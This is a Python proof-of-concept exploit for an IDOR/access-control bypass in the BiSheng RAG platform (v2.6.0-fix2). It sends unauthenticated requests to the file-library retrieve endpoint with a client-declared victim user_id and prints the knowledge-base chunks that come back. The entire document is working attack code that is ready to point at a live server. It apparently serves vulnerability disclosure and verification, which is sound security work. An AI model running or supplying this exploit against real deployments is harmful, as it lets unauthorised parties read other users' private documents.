#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 RAG retrieval ACL bypass via client-declared user identity (user_id) (CWE-639, CVSS 7.5)
# Dynamically verified 2026-11-21 against BiSheng v2.6.0-fix2.

import json
import os
import sys
import urllib.error
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
RAW_KB = os.environ.get("BISHENG_KB_ID", "")
VICTIM_USER_ID = int(os.environ.get("BISHENG_VICTIM_USER_ID", "1"))
QUERY = "BISHENG_MARKER_"
URL = BASE + "/api/v2/filelib/retrieve"

def request(payload):
    body = json.dumps(payload).encode()
    req = urllib.request.Request(URL, data=body, method="POST")
    req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=60) as response:
            return response.status, response.read()
    except urllib.error.HTTPError as error:
        return error.code, error.read()
    except urllib.error.URLError as error:
        return -1, repr(error).encode()

def report(label, status, raw):
    try:
        body = json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        print("[*] %s: HTTP %s (non-JSON body)" % (label, status))
        return None, 0
    if not isinstance(body, dict):
        print("[*] %s: HTTP %s (unexpected body)" % (label, status))
        return None, 0
    code = body.get("status_code")
    chunks = (body.get("data") or {}).get("chunks") or []
    print("[*] %s: HTTP %s business_code %s chunks %d"
          % (label, status, code, len(chunks)))
    for chunk in chunks[:5]:
        print("    knowledge_id=%s document_name=%s chunk_index=%s content_length=%d"
              % (chunk.get("knowledge_id"), chunk.get("document_name"),
                 chunk.get("chunk_index"), len(chunk.get("content") or "")))
    return code, len(chunks)

def main():
    if not RAW_KB.isdigit():
        print("[!] set BISHENG_KB_ID to a knowledge base id readable by the victim identity")
        return 2
    kb_id = int(RAW_KB)

    base_payload = {
        "query": QUERY,
        "knowledge_base_ids": [kb_id],
        "user_id": VICTIM_USER_ID,
        "top_k": 5,
    }
    status, raw = request(base_payload)
    code, count = report("A declared victim identity", status, raw)

    no_id_payload = {"query": QUERY, "knowledge_base_ids": [kb_id], "top_k": 5}
    status, raw = request(no_id_payload)
    report("B no user_id (default operator fallback)", status, raw)

    missing_user = dict(base_payload, user_id=999)
    status, raw = request(missing_user)
    report("C nonexistent user id", status, raw)

    missing_kb = dict(base_payload, knowledge_base_ids=[999999])
    status, raw = request(missing_kb)
    report("D nonexistent knowledge base id", status, raw)

    if code == 200 and count > 0:
        print("[+] chunk content was returned to an unauthenticated request that declared "
              "user_id=%d" % VICTIM_USER_ID)
        return 0
    print("[-] no chunk returned; verify the knowledge base id and that it has a parsed, "
          "embedded file")
    return 1

if __name__ == "__main__":
    sys.exit(main())
